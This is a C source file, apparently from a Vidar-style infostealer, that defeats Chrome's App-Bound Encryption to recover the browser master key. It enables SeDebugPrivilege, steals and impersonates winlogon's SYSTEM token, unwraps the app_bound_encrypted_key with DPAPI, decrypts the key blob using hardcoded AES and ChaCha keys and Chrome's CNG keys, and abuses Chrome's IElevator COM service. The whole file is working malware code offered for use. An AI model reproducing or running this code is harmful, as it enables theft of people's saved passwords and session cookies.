#include "v20.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <tlhelp32.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <ncrypt.h>

#include "util.h"

#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "ncrypt.lib")

/* Fixed keys from the key-blob scheme (InteliX LocalState.cs). */
static const unsigned char K1[32] = {
    179, 28, 110, 36, 26, 200, 70, 114, 141, 169, 193, 250, 196, 147, 102, 81,
    207, 251, 148, 77, 20, 58, 184, 22, 39, 107, 204, 109, 160, 40, 71, 135};
static const unsigned char K2[32] = {
    233, 143, 55, 215, 244, 225, 250, 67, 61, 25, 48, 77, 194, 37, 128, 66,
    9, 14, 45, 29, 126, 234, 118, 112, 212, 31, 115, 141, 8, 114, 150, 96};
static const unsigned char K3[32] = {
    204, 248, 161, 206, 197, 102, 5, 184, 81, 117, 82, 186, 26, 45, 6, 28,
    3, 162, 158, 144, 39, 79, 178, 252, 245, 155, 164, 183, 92, 57, 35, 144};

/* ---------------- impersonation ---------------- */
static int enable_priv(const char *name) {
    HANDLE tok;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return 0;
    LUID luid;
    int ok = 0;
    if (LookupPrivilegeValueA(NULL, name, &luid)) {
        TOKEN_PRIVILEGES tp;
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof tp, NULL, NULL) != 0;
    }
    CloseHandle(tok);
    return ok;
}

static DWORD find_pid(const char *exe) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe = {0};
    pe.dwSize = sizeof pe;
    DWORD pid = 0;
    if (Process32FirstW(snap, &pe)) {
        do {
            char name[MAX_PATH];
            if (!WideCharToMultiByte(CP_ACP, 0, pe.szExeFile, -1, name, sizeof name, NULL, NULL))
                continue;
            if (_stricmp(name, exe) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static HANDLE g_dup_token;

static int impersonate_winlogon(void) {
    int dbg = getenv("VIDAR_DEBUG") != NULL;
    if (!enable_priv("SeDebugPrivilege")) {
        if (dbg) printf("[v20] SeDebugPrivilege failed: %lu\n", GetLastError());
        return 0;
    }
    DWORD pid = find_pid("winlogon.exe");
    if (!pid) {
        if (dbg) printf("[v20] winlogon.exe not found\n");
        return 0;
    }
    HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!proc) {
        if (dbg) printf("[v20] OpenProcess(winlogon %lu) failed: %lu\n", pid, GetLastError());
        return 0;
    }
    HANDLE tok = NULL;
    int ok = 0;
    if (OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_QUERY, &tok)) {
        HANDLE dup = NULL;
        if (DuplicateTokenEx(tok, TOKEN_IMPERSONATE | TOKEN_QUERY | TOKEN_DUPLICATE,
                             NULL, SecurityImpersonation, TokenImpersonation, &dup)) {
            if (ImpersonateLoggedOnUser(dup)) {
                g_dup_token = dup;
                ok = 1;
                if (dbg) printf("[v20] impersonating winlogon ok\n");
            } else {
                if (dbg) printf("[v20] ImpersonateLoggedOnUser failed: %lu\n", GetLastError());
                CloseHandle(dup);
            }
        } else {
            if (dbg) printf("[v20] DuplicateTokenEx failed: %lu\n", GetLastError());
        }
        CloseHandle(tok);
    } else {
        if (dbg) printf("[v20] OpenProcessToken failed: %lu\n", GetLastError());
    }
    CloseHandle(proc);
    return ok;
}

static void revert_impersonation(void) {
    RevertToSelf();
    if (g_dup_token) { CloseHandle(g_dup_token); g_dup_token = NULL; }
}

/* ---------------- crypto helpers ---------------- */
static int b64(const char *in, size_t inlen, unsigned char *out, DWORD cap, DWORD *outlen) {
    char *t = (char *)malloc(inlen + 1);
    if (!t) return 0;
    memcpy(t, in, inlen);
    t[inlen] = 0;
    DWORD n = cap;
    int ok = CryptStringToBinaryA(t, 0, CRYPT_STRING_BASE64, out, &n, NULL, NULL) != 0;
    free(t);
    if (ok) *outlen = n;
    return ok;
}

static int dpapi(const unsigned char *in, DWORD inlen, unsigned char **out, DWORD *outlen) {
    DATA_BLOB a = {(DWORD)inlen, (BYTE *)in}, b = {0, NULL};
    if (!CryptUnprotectData(&a, NULL, NULL, NULL, NULL, 0, &b)) return 0;
    *out = b.pbData;
    *outlen = b.cbData;
    return 1;
}

static int gcm(const unsigned char key[32], const unsigned char *iv,
               const unsigned char *ct, ULONG ctlen, const unsigned char *tag,
               unsigned char *out, ULONG cap) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    int ok = 0;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) return 0;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto done;
    if (BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO mi;
    BCRYPT_INIT_AUTH_MODE_INFO(mi);
    mi.pbNonce = (PUCHAR)iv;
    mi.cbNonce = 12;
    mi.pbTag = (PUCHAR)tag;
    mi.cbTag = 16;
    ULONG w = 0;
    ok = BCryptDecrypt(kh, (PUCHAR)ct, ctlen, &mi, NULL, 0, out, cap, &w, 0) >= 0;
done:
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int chacha(const unsigned char key[32], const unsigned char *iv,
                  const unsigned char *ct, ULONG ctlen, const unsigned char *tag,
                  unsigned char *out, ULONG cap) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    int ok = 0;
    if (BCryptOpenAlgorithmProvider(&alg, L"CHACHA20_POLY1305", L"Microsoft Primitive Provider", 0) < 0)
        return 0;
    if (BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO mi;
    BCRYPT_INIT_AUTH_MODE_INFO(mi);
    mi.pbNonce = (PUCHAR)iv;
    mi.cbNonce = 12;
    mi.pbTag = (PUCHAR)tag;
    mi.cbTag = 16;
    ULONG w = 0;
    ok = BCryptDecrypt(kh, (PUCHAR)ct, ctlen, &mi, NULL, 0, out, cap, &w, 0) >= 0;
done:
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int cng_decrypt_name(const wchar_t *name, const unsigned char *in, DWORD inlen,
                            unsigned char *out, DWORD cap, DWORD *outlen) {
    NCRYPT_PROV_HANDLE prov = 0;
    NCRYPT_KEY_HANDLE key = 0;
    int ok = 0;
    if (NCryptOpenStorageProvider(&prov, L"Microsoft Software Key Storage Provider", 0) != 0)
        return 0;
    if (NCryptOpenKey(prov, &key, name, 0, 0) == 0) {
        DWORD n = 0;
        if (NCryptDecrypt(key, (PBYTE)in, inlen, NULL, NULL, 0, &n, 64) == 0) {
            if (n <= cap && NCryptDecrypt(key, (PBYTE)in, inlen, NULL, out, cap, &n, 64) == 0) {
                *outlen = n;
                ok = 1;
            }
        }
        NCryptFreeObject(key);
    }
    NCryptFreeObject(prov);
    return ok;
}

static int cng_decrypt(const unsigned char *in, DWORD inlen, unsigned char *out, DWORD cap,
                       DWORD *outlen) {
    return cng_decrypt_name(L"Google Chromekey1", in, inlen, out, cap, outlen);
}

/* ---------------- blob ---------------- */
typedef struct {
    int flag;
    const unsigned char *iv, *ct, *tag, *enc_key;
    size_t ct_len;
} key_blob;

static int parse_block(const unsigned char *b, size_t len, key_blob *out, size_t p);

static int parse_blob(const unsigned char *b, size_t len, key_blob *out) {
    memset(out, 0, sizeof *out);
    if (len < 8) return 0;
    unsigned count = *(const unsigned *)b;
    size_t p = 4;
    if (count > len - p) return 0;
    p += count;
    if (p + 4 > len) return 0;
    unsigned num = *(const unsigned *)(b + p);
    p += 4;

    /* InteliX layout: num == 32 means the 32-byte AES key follows. */
    if (num == 32 && p + 32 <= len) {
        out->flag = 32;
        out->enc_key = b + p;
        return 1;
    }
    /* Newer Chrome: [u32 path_len][path][u32 block_len][block] where
       block_len covers the rest of the blob. */
    if (num == len - p) {
        return parse_block(b, len, out, p);
    }
    return parse_block(b, len, out, p);
}

static int parse_block(const unsigned char *b, size_t len, key_blob *out, size_t p) {
    if (p + 1 > len) return 0;
    int flag = b[p++];
    if (flag == 1 || flag == 2) {
        if (p + 12 + 32 + 16 > len) return 0;
        out->flag = flag;
        out->iv = b + p; p += 12;
        out->ct = b + p; out->ct_len = 32; p += 32;
        out->tag = b + p;
        return 1;
    }
    if (flag == 3 || flag == 4 || flag == 35) {
        if (p + 32 + 12 + 32 + 16 > len) return 0;
        out->flag = flag;
        out->enc_key = b + p; p += 32;
        out->iv = b + p; p += 12;
        out->ct = b + p; out->ct_len = 32; p += 32;
        out->tag = b + p;
        return 1;
    }
    return 0;
}

static int resolve_key(const unsigned char *blob, size_t len, unsigned char out[32]) {
    key_blob kb;
    int dbg = getenv("VIDAR_DEBUG") != NULL;
    if (!parse_blob(blob, len, &kb)) {
        if (dbg) {
            printf("[v20] parse_blob failed (len=%zu) head=", len);
            for (size_t i = 0; i < (len < 48 ? len : 48); ++i) printf("%02x", blob[i]);
            printf("\n");
        }
        return 0;
    }
    if (dbg) printf("[v20] blob flag=%d\n", kb.flag);
    switch (kb.flag) {
    case 1:
        return gcm(K1, kb.iv, kb.ct, 32, kb.tag, out, 32);
    case 2:
        return chacha(K2, kb.iv, kb.ct, 32, kb.tag, out, 32);
    case 3:
    case 4: {
        static const wchar_t *names[] = {L"Google Chromekey1", L"Google Chromekey2",
                                         L"Google Chromekey3", NULL};
        unsigned char dec[64];
        for (int ni = 0; names[ni]; ++ni) {
            DWORD n = 0;
            int imp = impersonate_winlogon();
            int got = cng_decrypt_name(names[ni], kb.enc_key, 32, dec, sizeof dec, &n);
            if (imp) revert_impersonation();
            if (!got || n < 32) {
                if (dbg) printf("[v20] CNG %ls failed (imp=%d, len=%lu)\n",
                                names[ni], imp, (unsigned long)n);
                continue;
            }
            for (int xor = 0; xor < 2; ++xor) {
                unsigned char tmp[32];
                for (int i = 0; i < 32; ++i) tmp[i] = xor ? (dec[i] ^ K3[i]) : dec[i];
                if (gcm(tmp, kb.iv, kb.ct, 32, kb.tag, out, 32)) {
                    if (dbg) printf("[v20] key via %ls xor=%d\n", names[ni], xor);
                    return 1;
                }
            }
            if (dbg) printf("[v20] CNG %ls: gcm tag mismatch\n", names[ni]);
        }
        return 0;
    }
    case 32:
        memcpy(out, kb.enc_key, 32);
        return 1;
    default:
        return 0;
    }
}

/* ---------------- public ---------------- */
int v20_master_key(const char *local_state_path, unsigned char out[32]) {
    unsigned char *raw = NULL;
    size_t len = 0;
    if (!util_read_file(local_state_path, &raw, &len)) return 0;
    raw[len] = 0;
    char *p = strstr((char *)raw, "\"app_bound_encrypted_key\"");
    if (!p) { free(raw); return 0; }
    p = strchr(p, ':');
    if (!p) { free(raw); return 0; }
    ++p;
    while (*p == ' ' || *p == '\t') ++p;
    if (*p != '"') { free(raw); return 0; }
    ++p;
    char *end = strchr(p, '"');
    if (!end) { free(raw); return 0; }
    *end = 0;

    unsigned char b64buf[1024];
    DWORD blen = 0;
    int ok = 0;
    if (b64(p, strlen(p), b64buf, sizeof b64buf, &blen) && blen > 4) {
        /* skip the 4-byte APPB prefix */
        unsigned char *as_system = NULL, *as_user = NULL;
        DWORD syslen = 0, userlen = 0;
        int dbg = getenv("VIDAR_DEBUG") != NULL;
        if (dbg) printf("[v20] blob=%lu bytes\n", blen);
        if (impersonate_winlogon()) {
            if (dpapi(b64buf + 4, blen - 4, &as_system, &syslen)) {
                if (dbg) printf("[v20] SYSTEM unwrap: %lu bytes\n", syslen);
                /* after the SYSTEM unwrap, restore the user context */
                revert_impersonation();
                if (dpapi(as_system, syslen, &as_user, &userlen)) {
                    if (dbg) printf("[v20] user unwrap: %lu bytes\n", userlen);
                    ok = resolve_key(as_user, userlen, out);
                    if (dbg && !ok) printf("[v20] key blob parse/decrypt failed\n");
                } else if (dbg) {
                    printf("[v20] user DPAPI failed: %lu (elevated as another user?)\n", GetLastError());
                }
            }
            revert_impersonation();
        }
        if (as_system) LocalFree(as_system);
        if (as_user) LocalFree(as_user);
    }
    free(raw);
    return ok;
}

int v20_selftest(void) {
    /* flag 32 blob: u32 count=0 | u32 32 | key */
    unsigned char key[32];
    for (int i = 0; i < 32; ++i) key[i] = (unsigned char)(i * 7 + 3);
    unsigned char blob[8 + 32];
    memset(blob, 0, 4);
    *(unsigned *)(blob + 4) = 32;
    memcpy(blob + 8, key, 32);

    unsigned char got[32];
    if (!resolve_key(blob, sizeof blob, got) || memcmp(got, key, 32) != 0) {
        printf("  [FAIL] v20 blob parse (flag 32)\n");
        return 1;
    }
    printf("  [ok]   v20 blob parse (flag 32)\n");

    /* encrypt/decrypt a v20 value with that key */
    unsigned char iv[12], ct[16], tag[16], plain[16], back[32];
    for (int i = 0; i < 12; ++i) iv[i] = (unsigned char)(i + 1);
    memcpy(plain, "v20-selftest-ok!", 16);

    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE kh = NULL;
    int ok = 0;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) >= 0 &&
        BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) >= 0 &&
        BCryptGenerateSymmetricKey(alg, &kh, NULL, 0, key, 32, 0) >= 0) {
        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO mi;
        BCRYPT_INIT_AUTH_MODE_INFO(mi);
        mi.pbNonce = iv;
        mi.cbNonce = 12;
        mi.pbTag = tag;
        mi.cbTag = 16;
        ULONG w = 0;
        if (BCryptEncrypt(kh, plain, 16, &mi, NULL, 0, ct, 16, &w, 0) >= 0)
            ok = gcm(key, iv, ct, 16, tag, back, sizeof back) && memcmp(back, plain, 16) == 0;
    }
    if (kh) BCryptDestroyKey(kh);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);

    if (ok) printf("  [ok]   v20 AES-GCM value round-trip\n");
    else printf("  [FAIL] v20 AES-GCM value round-trip\n");
    return ok ? 0 : 1;
}

/* ---------------- service path (flag 4) ---------------- */
int v20_load_blob(const char *local_state_path, v20_blob *out) {
    memset(out, 0, sizeof *out);
    unsigned char *raw = NULL;
    size_t len = 0;
    if (!util_read_file(local_state_path, &raw, &len)) return 0;
    raw[len] = 0;
    char *p = strstr((char *)raw, "\"app_bound_encrypted_key\"");
    if (!p) { free(raw); return 0; }
    p = strchr(p, ':');
    if (!p) { free(raw); return 0; }
    ++p;
    while (*p == ' ' || *p == '\t') ++p;
    if (*p != '"') { free(raw); return 0; }
    ++p;
    char *end = strchr(p, '"');
    if (!end) { free(raw); return 0; }
    *end = 0;

    unsigned char b64buf[1024];
    DWORD blen = 0;
    int ok = 0;
    if (b64(p, strlen(p), b64buf, sizeof b64buf, &blen) && blen > 4) {
        unsigned char *as_system = NULL, *as_user = NULL;
        DWORD syslen = 0, userlen = 0;
        if (impersonate_winlogon() && dpapi(b64buf + 4, blen - 4, &as_system, &syslen)) {
            revert_impersonation();
            if (dpapi(as_system, syslen, &as_user, &userlen)) {
                key_blob kb;
                memset(&kb, 0, sizeof kb);
                if (parse_blob(as_user, userlen, &kb)) {
                    out->flag = kb.flag;
                    if (kb.enc_key) { memcpy(out->enc_key, kb.enc_key, 32); out->has_key = 1; }
                    if (kb.iv) memcpy(out->iv, kb.iv, 12);
                    if (kb.ct) memcpy(out->ct, kb.ct, 32);
                    if (kb.tag) memcpy(out->tag, kb.tag, 16);
                    ok = 1;
                }
            }
            revert_impersonation();
        }
        if (as_system) LocalFree(as_system);
        if (as_user) LocalFree(as_user);
    }
    free(raw);
    return ok;
}

typedef struct IElevatorVtbl {
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(void *, const GUID *, void **);
    ULONG(STDMETHODCALLTYPE *AddRef)(void *);
    ULONG(STDMETHODCALLTYPE *Release)(void *);
    HRESULT(STDMETHODCALLTYPE *RunRecovery)(void *, BSTR, BSTR, BSTR, BSTR, DWORD, BSTR *);
    HRESULT(STDMETHODCALLTYPE *EncryptData)(void *, int, BSTR, BSTR *);
    HRESULT(STDMETHODCALLTYPE *DecryptData)(void *, int, BSTR, BSTR *);
} IElevatorVtbl;

static const GUID CLSID_ELEVATOR = {
    0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const GUID IID_IELEVATOR = {
    0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};

int v20_com_decrypt(const v20_blob *b, unsigned char out[32]) {
    int dbg = getenv("VIDAR_DEBUG") != NULL;
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE) {
        if (dbg) printf("[v20] CoInitializeEx %#lx\n", (unsigned long)hr);
        return 0;
    }
    void *obj = NULL;
    hr = CoCreateInstance(&CLSID_ELEVATOR, NULL, CLSCTX_LOCAL_SERVER,
                          &IID_IELEVATOR, &obj);
    if (dbg) printf("[v20] CoCreateInstance hr=%#lx obj=%p\n", (unsigned long)hr, obj);
    if (FAILED(hr) || !obj) return 0;

    BSTR in = SysAllocStringByteLen((const char *)b->enc_key, 32);
    BSTR plain = NULL;
    IElevatorVtbl *vt = *(IElevatorVtbl **)obj;
    hr = vt->DecryptData(obj, b->flag, in, &plain);
    if (dbg) printf("[v20] DecryptData hr=%#lx len=%u\n", (unsigned long)hr,
                    plain ? SysStringByteLen(plain) : 0);
    int ok = 0;
    if (SUCCEEDED(hr) && plain && SysStringByteLen(plain) == 32) {
        unsigned char key[32];
        memcpy(key, plain, 32);
        ok = gcm(key, b->iv, b->ct, 32, b->tag, out, 32);
        if (dbg) printf("[v20] service key -> gcm %s\n", ok ? "ok" : "tag mismatch");
    }
    if (plain) SysFreeString(plain);
    SysFreeString(in);
    vt->Release(obj);
    CoUninitialize();
    return ok;
}

int v20_disp_decrypt(const v20_blob *b, unsigned char out[32]) {
    int dbg = getenv("VIDAR_DEBUG") != NULL;
    CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    void *obj = NULL;
    HRESULT hr = CoCreateInstance(&CLSID_ELEVATOR, NULL, CLSCTX_LOCAL_SERVER,
                                  &IID_IELEVATOR, &obj);
    if (dbg) printf("[v20] create hr=%#lx obj=%p\n", (unsigned long)hr, obj);
    if (FAILED(hr) || !obj) return 0;

    if (dbg) printf("[v20] QI(IDispatch)...\n");
    IDispatch *disp = NULL;
    hr = ((IElevatorVtbl *)obj)->QueryInterface(obj, &IID_IDispatch, (void **)&disp);
    if (dbg) printf("[v20] QI(IDispatch) hr=%#lx\n", (unsigned long)hr);
    if (FAILED(hr) || !disp) { ((IElevatorVtbl *)obj)->Release(obj); return 0; }

    OLECHAR *name = L"DecryptData";
    DISPID id = 0;
    hr = disp->lpVtbl->GetIDsOfNames(disp, &IID_NULL, &name, 1,
                                     LOCALE_USER_DEFAULT, &id);
    if (dbg) printf("[v20] GetIDsOfNames hr=%#lx id=%ld\n", (unsigned long)hr, (long)id);
    if (FAILED(hr)) { disp->lpVtbl->Release(disp); ((IElevatorVtbl *)obj)->Release(obj); return 0; }

    VARIANTARG args[2];
    VariantInit(&args[0]);
    VariantInit(&args[1]);
    args[0].vt = VT_I4;
    args[0].lVal = b->flag;
    args[1].vt = VT_BSTR;
    args[1].bstrVal = SysAllocStringByteLen((const char *)b->enc_key, 32);

    DISPPARAMS dp;
    dp.rgvarg = args;
    dp.rgdispidNamedArgs = NULL;
    dp.cArgs = 2;
    dp.cNamedArgs = 0;

    VARIANT res;
    VariantInit(&res);
    hr = disp->lpVtbl->Invoke(disp, id, &IID_NULL, LOCALE_USER_DEFAULT,
                              DISPATCH_METHOD, &dp, &res, NULL, NULL);
    if (dbg) printf("[v20] Invoke hr=%#lx vt=%u\n", (unsigned long)hr, res.vt);
    int ok = 0;
    if (SUCCEEDED(hr) && res.vt == VT_BSTR && SysStringByteLen(res.bstrVal) == 32) {
        unsigned char key[32];
        memcpy(key, res.bstrVal, 32);
        ok = gcm(key, b->iv, b->ct, 32, b->tag, out, 32);
        if (dbg) printf("[v20] disp key -> gcm %s\n", ok ? "ok" : "tag mismatch");
    }
    VariantClear(&res);
    SysFreeString(args[1].bstrVal);
    disp->lpVtbl->Release(disp);
    ((IElevatorVtbl *)obj)->Release(obj);
    CoUninitialize();
    return ok;
}
